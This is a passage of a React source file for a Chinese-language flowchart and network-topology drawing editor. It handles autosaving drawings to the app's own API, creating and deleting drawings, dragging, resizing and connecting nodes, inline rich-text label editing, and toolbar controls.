    const sid = selectedIdRef.current
    if (!sid) return true
    if (savingRef.current) return false
    if (!hasChangesRef.current) {
      if (!quiet) setMessage('没有需要保存的修改')
      return true
    }
    const canvas = canvasRef.current
    const image = canvas ? canvas.toDataURL('image/png') : drawingImageRef.current
    const version = changeVersionRef.current
    const saveTitle = titleRef.current
    const saveScene = sceneRef.current
    savingRef.current = true
    if (!quiet) setSaving(true)
    try {
      const data = await request(`/api/drawings/${sid}`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ title: saveTitle, image, scene: saveScene }),
      })
      const updated = data.item || {}
      if (selectedIdRef.current === sid) drawingImageRef.current = image
      setItems(prev => prev.map(item => item.id === sid ? {
        ...item,
        title: saveTitle,
        image,
        scene: saveScene,
        updated_at: updated.updated_at || item.updated_at,
        size: updated.size ?? item.size,
      } : item))
      if (changeVersionRef.current === version) {
        hasChangesRef.current = false
        setDirty(false)
      }
      if (selectedIdRef.current === sid) setMessage(`已自动保存 · ${updated.updated_at || ''}`)
      return true
    } catch (err) {
      setMessage(`保存失败：${err.message}`)
      return false
    } finally {
      savingRef.current = false
      if (!quiet) setSaving(false)
    }
  }, [request])

  const createDrawing = async () => {
    if (hasChangesRef.current && !(await saveDrawingNow(true))) return
    setBusy(true)
    setMessage('')
    try {
      const data = await request('/api/drawings', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: '未命名绘图' }) })
      setItems(prev => [data.item, ...prev])
      selectDrawing(data.item)
      setMessage('已新建流程图')
    } catch (err) { setMessage(err.message) } finally { setBusy(false) }
  }

  const switchDrawing = async (item) => {
    if (!item || item.id === selectedIdRef.current) return
    if (hasChangesRef.current && !(await saveDrawingNow(true))) return
    selectDrawing(item)
  }

  const deleteDrawing = async () => {
    const sid = selectedIdRef.current
    if (!sid) return
    if (!(await confirm(`确认删除绘图「${titleRef.current || '未命名绘图'}」？该操作不可恢复。`))) return
    setBusy(true)
    setMessage('')
    try {
      await request(`/api/drawings/${sid}`, { method: 'DELETE' })
      const remaining = items.filter(item => item.id !== sid)
      if (remaining.length) {
        setItems(remaining)
        selectDrawing(remaining[0])
      } else {
        const data = await request('/api/drawings', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: '未命名绘图' }) })
        setItems([data.item])
        selectDrawing(data.item)
      }
      setMessage('绘图已删除')
    } catch (err) { setMessage(err.message) } finally { setBusy(false) }
  }

  useEffect(() => {
    let alive = true
    const init = async () => {
      try {
        const data = await request('/api/drawings')
        let list = data.items || []
        if (!list.length) {
          const created = await request('/api/drawings', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ title: '未命名绘图' }) })
          list = [created.item]
        }
        if (!alive) return
        setItems(list)
        selectDrawing(list[0])
      } catch (err) { if (alive) setMessage(err.message) }
    }
    init()
    return () => { alive = false }
  }, [request, selectDrawing])

  useEffect(() => {
    const id = setInterval(() => {
      if (selectedIdRef.current && hasChangesRef.current && !savingRef.current) void saveDrawingNow(true)
    }, 1000)
    return () => clearInterval(id)
  }, [saveDrawingNow])

  useEffect(() => () => {
    if (selectedIdRef.current && hasChangesRef.current && canvasRef.current) {
      const image = canvasRef.current.toDataURL('image/png')
      const sid = selectedIdRef.current
      const body = JSON.stringify({ title: titleRef.current, image, scene: sceneRef.current })
      fetch(`/api/drawings/${sid}`, {
        method: 'PUT',
        headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '', 'Content-Type': 'application/json' },
        body,
      }).catch(() => {})
    }
  }, [])

  useEffect(() => {
    const frame = requestAnimationFrame(centerCanvasView)
    return () => cancelAnimationFrame(frame)
  }, [centerCanvasView])

  const pointFromEvent = (event) => {
    const canvas = canvasRef.current
    const rect = canvas.getBoundingClientRect()
    const size = canvasSizeRef.current
    const pending = pendingViewShiftRef.current
    return {
      x: (event.clientX - rect.left) * (size.w / rect.width) + (pending?.canvasDx || 0),
      y: (event.clientY - rect.top) * (size.h / rect.height) + (pending?.canvasDy || 0),
    }
  }

  const eraseAt = (point) => {
    const radius = Math.max(12, Number(brush) * 3)
    const remaining = sceneRef.current.strokes.filter(stroke => !stroke.points.some(pt => Math.hypot(pt[0] - point.x, pt[1] - point.y) <= radius))
    if (remaining.length !== sceneRef.current.strokes.length) {
      if (!eraserPushedRef.current) {
        pushHistory()
        eraserPushedRef.current = true
      }
      sceneRef.current.strokes = remaining
      markDirty()
      renderScene()
    }
  }

  const deleteSelection = useCallback(() => {
    const selected = selectionRef.current
    if (!selected) return
    pushHistory()
    if (selected.type === 'node') {
      sceneRef.current.nodes = sceneRef.current.nodes.filter(node => node.id !== selected.id)
      sceneRef.current.edges = sceneRef.current.edges.filter(edge => edge.from !== selected.id && edge.to !== selected.id)
      if (edgeStartIdRef.current === selected.id) {
        edgeStartIdRef.current = ''
        setEdgeStartId('')
      }
    } else if (selected.type === 'edge') {
      sceneRef.current.edges = sceneRef.current.edges.filter(edge => edge.id !== selected.id)
    }
    selectionRef.current = null
    setSelection(null)
    setInlineEdit(null)
    markDirty()
    renderScene()
    setMessage('已删除选中对象')
  }, [markDirty, renderScene, pushHistory])

  useEffect(() => {
    const onKeyDown = (event) => {
      const tag = document.activeElement?.tagName
      if (tag === 'INPUT' || tag === 'TEXTAREA' || tag === 'SELECT' || document.activeElement?.isContentEditable) return
      const modifier = event.ctrlKey || event.metaKey
      const key = String(event.key || '').toLowerCase()
      if (modifier && key === 'z') {
        event.preventDefault()
        if (event.shiftKey) redo()
        else undo()
        return
      }
      if (modifier && key === 'y') {
        event.preventDefault()
        redo()
        return
      }
      if ((event.key === 'Delete' || event.key === 'Backspace') && selectionRef.current) {
        event.preventDefault()
        deleteSelection()
      }
    }
    window.addEventListener('keydown', onKeyDown)
    return () => window.removeEventListener('keydown', onKeyDown)
  }, [deleteSelection, undo, redo])

  const beginInlineNodeEdit = useCallback((node, selectAll = true) => {
    if (!node) return
    const baseFontSize = node.type === 'text'
      ? clampFlowFontSize(node.fontSize, FLOW_TEXT_FONT_SIZE)
      : clampFlowFontSize(node.fontSize, 18)
    const baseTextColor = flowSafeColor(node.textColor, flowSafeColor(node.color, DRAWING_DEFAULT_COLOR))
    const runs = flowNodeRuns(node)
    inlineRunsRef.current = runs
    inlineSelectionRef.current = { start: 0, end: 0 }
    setInlineSelectionInfo(null)
    setInlineEdit({
      kind: 'node',
      id: node.id,
      html: flowRunsHtml(runs, { fontSize: baseFontSize, color: baseTextColor }),
      version: 0,
      restoreSelection: null,
      originalText: String(node.text || ''),
      originalRunsJson: JSON.stringify(runs),
      selectAll,
      left: node.type === 'text' ? node.x : node.x + 6,
      top: node.type === 'text' ? node.y : node.y + 6,
      width: node.type === 'text' ? Math.max(node.w, 180) : Math.max(40, node.w - 12),
      height: node.type === 'text' ? Math.max(node.h, 36) : Math.max(32, node.h - 12),
      color: node.color || DRAWING_DEFAULT_COLOR,
      textColor: baseTextColor,
      fontSize: baseFontSize,
      textAlign: node.type === 'text' ? 'left' : 'center',
    })
  }, [])

  const beginEdgeLabelEdit = useCallback((edge) => {
    if (!edge) return
    const nodeMap = new Map(sceneRef.current.nodes.map(node => [node.id, node]))
    const geometry = flowEdgeGeometry(edge, nodeMap)
    if (!geometry) return
    const mid = flowPolylineMidpoint(geometry.points)
    const edgeFontSize = clampFlowFontSize(edge.fontSize, FLOW_EDGE_FONT_SIZE)
    const baseTextColor = flowSafeColor(edge.textColor, flowSafeColor(edge.color, DRAWING_DEFAULT_COLOR))
    const runs = flowEdgeRuns(edge)
    const editHeight = Math.max(36, edgeFontSize * 1.8)
    const editWidth = Math.max(180, edgeFontSize * 12)
    inlineRunsRef.current = runs
    inlineSelectionRef.current = { start: 0, end: 0 }
    setInlineSelectionInfo(null)
    setInlineEdit({
      kind: 'edge',
      id: edge.id,
      html: flowRunsHtml(runs, { fontSize: edgeFontSize, color: baseTextColor }),
      version: 0,
      restoreSelection: null,
      originalText: String(edge.label || ''),
      originalRunsJson: JSON.stringify(runs),
      selectAll: true,
      left: mid.x - editWidth / 2,
      top: mid.y - editHeight / 2,
      width: editWidth,
      height: editHeight,
      color: edge.color || DRAWING_DEFAULT_COLOR,
      textColor: baseTextColor,
      fontSize: edgeFontSize,
      textAlign: 'center',
    })
  }, [])

  const commitInlineEdit = useCallback(() => {
    if (!inlineEdit) return
    const scene = sceneRef.current
    const editorRuns = inlineEditorRef.current ? flowParseEditorRuns(inlineEditorRef.current) : inlineRunsRef.current
    const normalized = flowNormalizeRuns(editorRuns)
    const plain = flowRunsPlainText(normalized)
    const changed = plain !== String(inlineEdit.originalText ?? '') || JSON.stringify(normalized) !== String(inlineEdit.originalRunsJson || '[]')
    if (changed) {
      pushHistory()
      if (inlineEdit.kind === 'node') {
        const node = scene.nodes.find(item => item.id === inlineEdit.id)
        if (node) {
          node.text = plain
          node.fontSize = clampFlowFontSize(inlineEdit.fontSize, node.type === 'text' ? FLOW_TEXT_FONT_SIZE : 18)
          const textColor = flowSafeColor(inlineEdit.textColor, '')
          if (textColor) node.textColor = textColor
          else delete node.textColor
          const compact = flowCompactRichText(normalized, plain)
          if (compact) node.richText = compact
          else delete node.richText
          if (node.type === 'text') measureFlowTextNode(node)
          markDirty()
          renderScene()
        }
      } else if (inlineEdit.kind === 'edge') {
        const edge = scene.edges.find(item => item.id === inlineEdit.id)
        if (edge) {
          edge.label = plain
          edge.fontSize = clampFlowFontSize(inlineEdit.fontSize, FLOW_EDGE_FONT_SIZE)
          const textColor = flowSafeColor(inlineEdit.textColor, '')
          if (textColor) edge.textColor = textColor
          else delete edge.textColor
          const compact = flowCompactRichText(normalized, plain)
          if (compact) edge.richText = compact
          else delete edge.richText
          markDirty()
          renderScene()
        }
      }
    }
    inlineRunsRef.current = []
    inlineSelectionRef.current = { start: 0, end: 0 }
    setInlineSelectionInfo(null)
    setInlineEdit(null)
  }, [inlineEdit, markDirty, measureFlowTextNode, renderScene, pushHistory])

  const cancelInlineEdit = () => {
    inlineCancelRef.current = true
    inlineRunsRef.current = []
    inlineSelectionRef.current = { start: 0, end: 0 }
    setInlineSelectionInfo(null)
    setInlineEdit(null)
  }

  const handleInlineBlur = (event) => {
    if (inlineCancelRef.current) {
      inlineCancelRef.current = false
      return
    }
    const related = event?.relatedTarget
    if (toolbarInteractionRef.current || (related && related.closest && related.closest('.flow-toolbar'))) return
    window.setTimeout(() => {
      if (toolbarInteractionRef.current) return
      const active = document.activeElement
      if (active && active.closest && active.closest('.flow-toolbar')) return
      commitInlineEdit()
    }, 0)
  }

  const handleInlineInput = () => {
    const runs = captureInlineEditorRuns()
    const selection = flowSelectionOffsets(inlineEditorRef.current) || inlineSelectionRef.current
    inlineSelectionRef.current = selection
    updateInlineSelectionInfo(runs, selection)
  }

  const handleInlineSelection = () => {
    captureInlineSelection()
  }

  const handleInlinePaste = (event) => {
    event.preventDefault()
    const text = event.clipboardData?.getData('text/plain') || ''
    flowInsertTextAtSelection(inlineEditorRef.current, text)
    handleInlineInput()
  }

  const handleInlineKeyDown = (event) => {
    if (event.key === 'Escape') {
      event.preventDefault()
      cancelInlineEdit()
    } else if (event.key === 'Enter' && !event.shiftKey) {
      event.preventDefault()
      commitInlineEdit()
    } else if (event.key === 'Enter' && event.shiftKey) {
      event.preventDefault()
      flowInsertTextAtSelection(inlineEditorRef.current, '\n')
      handleInlineInput()
    }
  }

  useEffect(() => {
    if (!inlineEdit) return undefined
    const frame = requestAnimationFrame(() => {
      const editor = inlineEditorRef.current
      if (!editor) return
      editor.focus()
      if (inlineEdit.restoreSelection) {
        flowSetSelectionOffsets(editor, inlineEdit.restoreSelection.start, inlineEdit.restoreSelection.end)
      } else if (inlineEdit.selectAll) {
        const range = document.createRange()
        range.selectNodeContents(editor)
        const selection = window.getSelection()
        if (selection) {
          selection.removeAllRanges()
          selection.addRange(range)
        }
      } else {
        const length = flowRunsPlainText(inlineRunsRef.current).length
        flowSetSelectionOffsets(editor, length, length)
      }
      const selection = flowSelectionOffsets(editor) || inlineSelectionRef.current
      inlineSelectionRef.current = selection
      updateInlineSelectionInfo(inlineRunsRef.current, selection)
    })
    return () => cancelAnimationFrame(frame)
  }, [inlineEdit?.kind, inlineEdit?.id, inlineEdit?.version])

  useEffect(() => {
    if (!inlineEdit) return undefined
    const onSelectionChange = () => {
      const editor = inlineEditorRef.current
      const selection = window.getSelection()
      if (!editor || !selection || !selection.rangeCount) return
      const range = selection.getRangeAt(0)
      if (!editor.contains(range.startContainer) || !editor.contains(range.endContainer)) return
      captureInlineSelection()
    }
    document.addEventListener('selectionchange', onSelectionChange)
    return () => document.removeEventListener('selectionchange', onSelectionChange)
  }, [inlineEdit?.kind, inlineEdit?.id, inlineEdit?.version])

  useEffect(() => {
    if (!highlightMenuOpen) return undefined
    const onDocumentDown = (event) => {
      if (!highlightMenuRef.current || !highlightMenuRef.current.contains(event.target)) {
        setHighlightMenuOpen(false)
      }
    }
    document.addEventListener('mousedown', onDocumentDown)
    return () => document.removeEventListener('mousedown', onDocumentDown)
  }, [highlightMenuOpen])

  const editSelection = () => {
    const selected = selectionRef.current
    if (!selected) return
    if (selected.type === 'node') {
      const node = sceneRef.current.nodes.find(item => item.id === selected.id)
      if (node) beginInlineNodeEdit(node, true)
    } else if (selected.type === 'edge') {
      const edge = sceneRef.current.edges.find(item => item.id === selected.id)
      if (edge) beginEdgeLabelEdit(edge)
    }
  }

  const startStroke = (event) => {
    if (event.button !== undefined && event.button !== 0) return
    event.preventDefault()
    const canvas = canvasRef.current
    if (!canvas) return
    try { canvas.focus({ preventScroll: true }) } catch { /* ignore */ }
    const point = pointFromEvent(event)
    if (tool === 'select') {
      const selected = selectionRef.current
      if (selected?.type === 'node') {
        const activeNode = sceneRef.current.nodes.find(item => item.id === selected.id)
        if (activeNode) {
          const resizeCorner = { x: activeNode.x + activeNode.w, y: activeNode.y + activeNode.h }
          if (Math.hypot(point.x - resizeCorner.x, point.y - resizeCorner.y) <= 15 / (zoomRef.current || 1)) {
            resizeRef.current = { active: true, id: activeNode.id, startX: point.x, startY: point.y, w: activeNode.w, h: activeNode.h, historyPushed: false }
            try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
            setMessage('拖动右下角黄色控制点调整节点大小')
            return
          }
          for (const side of ['left', 'right', 'top', 'bottom']) {
            const anchor = flowSideAnchor(activeNode, side)
            if (Math.hypot(point.x - anchor.x, point.y - anchor.y) <= 13 / (zoomRef.current || 1)) {
              connectRef.current = { active: true, fromId: activeNode.id, fromSide: side, targetId: '', pointer: { x: point.x, y: point.y } }
              try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
              renderScene()
              setMessage('拖到目标节点上松开即可快速连线')
              return
            }
          }
        }
      }
      const node = hitFlowNode(point)
      if (node) {
        applySelection({ type: 'node', id: node.id })
        dragRef.current = { active: true, id: node.id, offsetX: point.x - node.x, offsetY: point.y - node.y, historyPushed: false }
        try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
        setMessage('拖动节点调整位置；拖四边蓝点快速连线；双击或按“编辑文字”修改文字')
        return
      }
      const edge = hitFlowEdge(point)
      if (edge) {
        applySelection({ type: 'edge', id: edge.id })
        setMessage('已选中连线；双击编辑标签，Delete 删除')
        return
      }
      applySelection(null)
      const wrap = canvasWrapRef.current
      if (!wrap) return
      try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
      panningRef.current = {
        active: true,
        startX: event.clientX,
        startY: event.clientY,
        scrollLeft: wrap.scrollLeft,
        scrollTop: wrap.scrollTop,
      }
      return
    }
    if (tool === 'pen') {
      currentStrokeRef.current = { id: drawingUid('stroke'), color, width: Number(brush), points: [[point.x, point.y]] }
      try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
      renderScene()
      return
    }
    if (tool === 'eraser') {
      eraserRef.current = true
      eraserPushedRef.current = false
      try { canvas.setPointerCapture(event.pointerId) } catch { /* ignore */ }
      eraseAt(point)
      return
    }
    if (tool === 'text') {
      const text = String(nodeText || '').trim() || '文字'
      const size = applyFutureFont
        ? clampFlowFontSize(futureFontSize, FLOW_TEXT_FONT_SIZE)
        : clampFlowFontSize(fontSize, FLOW_TEXT_FONT_SIZE)
      const ctx = canvas.getContext('2d')
      ctx.font = `${size}px sans-serif`
      const lines = text.split('\n')
      const width = Math.ceil(Math.max(40, Math.max(...lines.map(line => ctx.measureText(line).width))) + 8)
      const height = Math.ceil(size * 1.4 * lines.length) + 4
      pushHistory()
      const expansion = ensureCanvasArea(point.x, point.y, point.x + width, point.y + height)
      const node = {
        id: drawingUid('text'),
        type: 'text',
        x: drawingSnap(drawingClamp(point.x + expansion.addLeft, 0, expansion.width - 40)),
        y: drawingSnap(drawingClamp(point.y + expansion.addTop, 0, expansion.height - 30)),
        w: width,
        h: height,
        text,
        color,
        fontSize: size,
      }
      sceneRef.current.nodes.push(node)
      applySelection({ type: 'node', id: node.id })
      markDirty()
      setTool('select')
      renderScene()
      beginInlineNodeEdit(node, true)
      setMessage('已添加文字：直接输入内容，Enter 完成，Esc 取消；可拖动位置')
      return
    }
    if (FLOW_SHAPES[tool]) {
      const spec = FLOW_SHAPES[tool]
      const label = String(nodeText || '').trim() || spec.label
      const rawX = point.x - spec.w / 2
      const rawY = point.y - spec.h / 2
      pushHistory()
      const expansion = ensureCanvasArea(rawX, rawY, rawX + spec.w, rawY + spec.h)
      const x = drawingSnap(drawingClamp(rawX + expansion.addLeft, 0, expansion.width - spec.w))
      const y = drawingSnap(drawingClamp(rawY + expansion.addTop, 0, expansion.height - spec.h))
      const node = {
        id: drawingUid('node'),
        type: tool,
        x,
        y,
        w: spec.w,
        h: spec.h,
        text: label,
        color,
        fontSize: applyFutureFont ? clampFlowFontSize(futureFontSize, FLOW_TEXT_FONT_SIZE) : spec.fontSize,
      }
      sceneRef.current.nodes.push(node)
      applySelection({ type: 'node', id: node.id })
      markDirty()
      setTool('select')
      renderScene()
      beginInlineNodeEdit(node, true)
      setMessage('节点已创建：直接输入文字，Enter 完成；可拖动节点或拖四边蓝点快速连线')
      return
    }
    if (tool === 'edge') {
      const node = hitFlowNode(point)
      if (!node) {
        edgeStartIdRef.current = ''
        setEdgeStartId('')
        renderScene()
        setMessage('请点击一个节点作为连线起点，或选择“选择/拖动”后拖节点蓝点快速连线')
        return
      }
      if (!edgeStartIdRef.current) {
        edgeStartIdRef.current = node.id
        setEdgeStartId(node.id)
        renderScene()
        setMessage('已选择起点，请点击终点节点')
        return
      }
      if (edgeStartIdRef.current === node.id) {
        edgeStartIdRef.current = ''
        setEdgeStartId('')
        renderScene()
        setMessage('已取消连线')
        return
      }
      const fromNode = sceneRef.current.nodes.find(item => item.id === edgeStartIdRef.current)
      const autoSides = fromNode ? flowAutoSides(fromNode, node) : { fromSide: 'right' }
      const edge = {
        id: drawingUid('edge'),
        from: edgeStartIdRef.current,
        to: node.id,
        fromSide: autoSides.fromSide,
        label: String(edgeLabel || '').trim(),
        color,
        fontSize: applyFutureFont ? clampFlowFontSize(futureFontSize, FLOW_TEXT_FONT_SIZE) : FLOW_EDGE_FONT_SIZE,
      }
      pushHistory()
      sceneRef.current.edges.push(edge)
      edgeStartIdRef.current = ''
      setEdgeStartId('')
      applySelection({ type: 'edge', id: edge.id })
      markDirty()
      setTool('select')
      renderScene()
      setMessage('连线已创建：拖动节点时连线自动跟随；双击连线可编辑标签')
    }
  }

  const moveStroke = (event) => {
    if (panningRef.current.active) {
      event.preventDefault()
      const wrap = canvasWrapRef.current
      if (!wrap) return
      const pan = panningRef.current
      wrap.scrollLeft = pan.scrollLeft - (event.clientX - pan.startX)
      wrap.scrollTop = pan.scrollTop - (event.clientY - pan.startY)
      return
    }
    const point = pointFromEvent(event)
    if (connectRef.current.active) {
      event.preventDefault()
      connectRef.current.pointer = point
      const target = hitFlowNode(point)
      connectRef.current.targetId = target && target.id !== connectRef.current.fromId ? target.id : ''
      renderScene()
      return
    }
    if (resizeRef.current.active) {
      event.preventDefault()
      const node = sceneRef.current.nodes.find(item => item.id === resizeRef.current.id)
      if (node) {
        if (!resizeRef.current.historyPushed) {
          pushHistory()
          resizeRef.current.historyPushed = true
        }
        const rawWidth = Math.max(72, resizeRef.current.w + (point.x - resizeRef.current.startX))
        const rawHeight = Math.max(54, resizeRef.current.h + (point.y - resizeRef.current.startY))
        const expansion = ensureCanvasArea(node.x, node.y, node.x + rawWidth, node.y + rawHeight)
        node.w = Math.max(72, drawingSnap(drawingClamp(rawWidth, 72, expansion.width - node.x)))
        node.h = Math.max(54, drawingSnap(drawingClamp(rawHeight, 54, expansion.height - node.y)))
        if (expansion.expanded) setMessage(`画布已自动扩展为 ${expansion.width} × ${expansion.height}`)
        markDirty()
        renderScene()
      }
      return
    }
    if (dragRef.current.active) {
      event.preventDefault()
      const node = sceneRef.current.nodes.find(item => item.id === dragRef.current.id)
      if (node) {
        if (!dragRef.current.historyPushed) {
          pushHistory()
          dragRef.current.historyPushed = true
        }
        const desiredX = point.x - dragRef.current.offsetX
        const desiredY = point.y - dragRef.current.offsetY
        const expansion = ensureCanvasArea(desiredX, desiredY, desiredX + node.w, desiredY + node.h)
        node.x = drawingSnap(drawingClamp(desiredX + expansion.addLeft, 0, expansion.width - node.w))
        node.y = drawingSnap(drawingClamp(desiredY + expansion.addTop, 0, expansion.height - node.h))
        if (expansion.expanded) setMessage(`画布已自动扩展为 ${expansion.width} × ${expansion.height}，继续拖向边界可无限扩展`)
        markDirty()
        renderScene()
      }
      return
    }
    if (currentStrokeRef.current) {
      event.preventDefault()
      currentStrokeRef.current.points.push([point.x, point.y])
      renderScene()
      return
    }
    if (eraserRef.current) {
      event.preventDefault()
      eraseAt(point)
    }
  }

  const endStroke = (event) => {
    if (panningRef.current.active) {
      panningRef.current.active = false
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
      return
    }
    if (connectRef.current.active) {
      const connection = connectRef.current
      const target = hitFlowNode(pointFromEvent(event))
      if (target && target.id !== connection.fromId) {
        const edge = {
          id: drawingUid('edge'),
          from: connection.fromId,
          to: target.id,
          fromSide: connection.fromSide,
          label: '',
          color,
          fontSize: applyFutureFont ? clampFlowFontSize(futureFontSize, FLOW_TEXT_FONT_SIZE) : FLOW_EDGE_FONT_SIZE,
        }
        pushHistory()
        sceneRef.current.edges.push(edge)
        applySelection({ type: 'edge', id: edge.id })
        markDirty()
        renderScene()
        setMessage('快速连线已创建：拖动节点时连线自动跟随；双击连线可编辑标签')
      } else {
        setMessage('已取消连线；请把蓝点拖到另一个节点上')
      }
      connectRef.current = { active: false, fromId: '', fromSide: 'right', targetId: '', pointer: { x: 0, y: 0 } }
      renderScene()
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
      return
    }
    if (resizeRef.current.active) {
      resizeRef.current.active = false
      markDirty()
      renderScene()
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
      return
    }
    if (dragRef.current.active) {
      dragRef.current.active = false
      markDirty()
      renderScene()
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
      return
    }
    if (currentStrokeRef.current) {
      const stroke = currentStrokeRef.current
      currentStrokeRef.current = null
      if (stroke.points.length > 1) {
        pushHistory()
        sceneRef.current.strokes.push(stroke)
        markDirty()
      }
      renderScene()
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
      return
    }
    if (eraserRef.current) {
      eraserRef.current = false
      eraserPushedRef.current = false
      try { canvasRef.current?.releasePointerCapture?.(event.pointerId) } catch { /* ignore */ }
    }
  }

  const handleDoubleClick = (event) => {
    if (tool !== 'select') return
    const point = pointFromEvent(event)
    const node = hitFlowNode(point)
    if (node) {
      applySelection({ type: 'node', id: node.id })
      beginInlineNodeEdit(node, false)
      setMessage('直接输入节点文字，Enter 完成，Shift+Enter 换行，Esc 取消')
      return
    }
    const edge = hitFlowEdge(point)
    if (edge) {
      applySelection({ type: 'edge', id: edge.id })
      beginEdgeLabelEdit(edge)
      setMessage('输入连线标签，Enter 完成，Esc 取消')
    }
  }

  const clearCanvas = () => {
    const currentScene = sceneRef.current
    const hasContent = currentScene.nodes.length > 0 || currentScene.edges.length > 0 || currentScene.strokes.length > 0 || Boolean(currentScene.baseImage)
    if (hasContent) pushHistory()
    sceneRef.current = createFlowScene()
    syncFutureFontFromScene(sceneRef.current)
    const resetCanvas = { ...sceneRef.current.canvas }
    canvasSizeRef.current = resetCanvas
    gridCanvasRef.current = null
    setCanvasSize(resetCanvas)
    pendingViewShiftRef.current = null
    currentStrokeRef.current = null
    baseImageObjRef.current = null
    dragRef.current = { active: false, id: '', offsetX: 0, offsetY: 0, historyPushed: false }
    resizeRef.current = { active: false, id: '', startX: 0, startY: 0, w: 0, h: 0, historyPushed: false }
    connectRef.current = { active: false, fromId: '', fromSide: 'right', targetId: '', pointer: { x: 0, y: 0 } }
    edgeStartIdRef.current = ''
    setEdgeStartId('')
    setInlineEdit(null)
    applySelection(null)
    markDirty()
    renderScene()
    setMessage('画布已清空，等待自动保存')
  }

  const selectedFontTarget = flowFontTarget()
  const inlinePartial = Boolean(inlineEdit && inlineSelectionInfo && inlineSelectionInfo.start < inlineSelectionInfo.end)
  const inlineBase = inlineBaseStyle()
  const selectedFontValue = selectedFontTarget ? selectedFontTarget.size : null
  const fontControlValue = inlinePartial
    ? clampFlowFontSize(inlineSelectionInfo.fontSize, inlineBase.fontSize)
    : inlineEdit
      ? inlineBase.fontSize
      : selectedFontValue ?? (applyFutureFont ? futureFontSize : clampFlowFontSize(fontSize, FLOW_TEXT_FONT_SIZE))
  const canChangeFont = Boolean(selectedFontTarget || applyFutureFont || tool === 'text' || inlineEdit)
  const fontControlOptions = Array.from(new Set([...FLOW_FONT_OPTIONS, fontControlValue])).sort((a, b) => a - b)
  const canStyleText = Boolean(selectedFontTarget || inlineEdit)
  const activeTextColor = inlinePartial
    ? inlineSelectionInfo.color
    : inlineEdit
      ? inlineBase.color
      : selectedFontTarget
        ? (selectedFontTarget.item.textColor || selectedFontTarget.item.color || DRAWING_DEFAULT_COLOR)
        : DRAWING_DEFAULT_COLOR
  const textColorInput = flowColorInputValue(activeTextColor, DRAWING_DEFAULT_COLOR)
  const highlightControlValue = inlinePartial
    ? flowNormalizeHighlight(inlineSelectionInfo.background)
    : inlineEdit
      ? flowNormalizeHighlight(inlineSelectionInfo?.background || '')
      : selectedFontTarget
        ? flowCommonHighlight(selectedFontTarget.type === 'node' ? flowNodeRuns(selectedFontTarget.item) : flowEdgeRuns(selectedFontTarget.item))
        : ''
  const highlightControlPreset = FLOW_HIGHLIGHT_PRESETS.find(item => item.value === highlightControlValue) || FLOW_HIGHLIGHT_PRESETS[0]
  const fontControlHint = inlinePartial
    ? `已选中 ${inlineSelectionInfo.length} 字，仅修改选中文字${inlineSelectionInfo.text ? `：${inlineSelectionInfo.text.slice(0, 14)}${inlineSelectionInfo.text.length > 14 ? '…' : ''}` : ''}`
    : inlineEdit
      ? '编辑中：未选中片段时修改整个节点/连线文字；拖动鼠标可只选中一部分'
      : selectedFontTarget
        ? `${applyFutureFont ? '修改选中对象并同步后续新文字' : '仅修改选中'}：${selectedFontTarget.label}`
        : applyFutureFont
          ? '后续新文字（文字、图形文字、连线标签）使用此字号'
          : tool === 'text'
            ? '设置下一个文字节点的字号'
            : '先选中文字/节点/连线，或勾选“后续新文字沿用此字号”'

  return <>
    <div className="drawing-workspace">
      <Panel title="绘图列表" eyebrow="DRAWINGS" className="notebook-list-panel drawing-list-panel" right={<span className="micro">{items.length}</span>}>
        <div className="drawing-list-toolbar"><button className="primary" onClick={createDrawing} disabled={busy}>＋ 新建流程图</button></div>
        <div className="drawing-list">
          {items.map(item => <button key={item.id} className={`drawing-item ${item.id === selectedId ? 'active' : ''}`} onClick={() => switchDrawing(item)}>
            <div className="drawing-thumb">{item.image ? <img src={item.image} alt="" /> : <span>空白画布</span>}</div>
            <strong>{item.title || '未命名绘图'}</strong>
            <small>{item.updated_at?.slice(0, 16) || ''}</small>
          </button>)}
          {!items.length && <div className="empty">还没有绘图</div>}
        </div>
      </Panel>
      <Panel title={title || '流程图 / 网络拓扑'} eyebrow="FLOWCHART / TOPOLOGY / ANNOTATION" className="notebook-editor-panel drawing-editor-panel" right={<div className="quick-buttons"><span className={`drawing-save-state ${dirty ? 'dirty' : ''}`}>{dirty ? (saving ? '保存中…' : '等待自动保存') : '已保存'}</span><button className="ghost" onClick={() => saveDrawingNow(false)} disabled={busy || saving}>立即保存</button></div>}>
        <div className="drawing-editor">
          <div
            className="flow-toolbar"
            onPointerDownCapture={() => { toolbarInteractionRef.current = true; window.clearTimeout(toolbarTimerRef.current); toolbarTimerRef.current = window.setTimeout(() => { toolbarInteractionRef.current = false }, 800) }}
            onClickCapture={event => {
              if (!inlineEdit) return
              const target = event.target
              if (target && target.closest && target.closest('select, input')) return
              const selection = { ...(inlineSelectionRef.current || { start: 0, end: 0 }) }
              requestAnimationFrame(() => {
                const editor = inlineEditorRef.current
                if (!editor) return
                editor.focus()
                flowSetSelectionOffsets(editor, selection.start, selection.end)
                captureInlineSelection()
              })
            }}
          >
            <div className="flow-tool-section">
              <span className="flow-tool-label">工具</span>
              {FLOW_BASIC_TOOLS.map(([value, label]) => <button key={value} className={tool === value ? 'primary' : 'ghost'} onClick={() => { setTool(value); setMessage('') }}>{label}</button>)}
            </div>
            <div className="flow-tool-section">
              <span className="flow-tool-label">流程图 / 网络拓扑</span>
              {FLOW_SHAPE_TOOLS.map(([value, label]) => <button key={value} className={tool === value ? 'primary' : 'ghost'} onClick={() => { setTool(value); setMessage('') }}>{label}</button>)}
            </div>
            <div className="flow-tool-section flow-font-section">
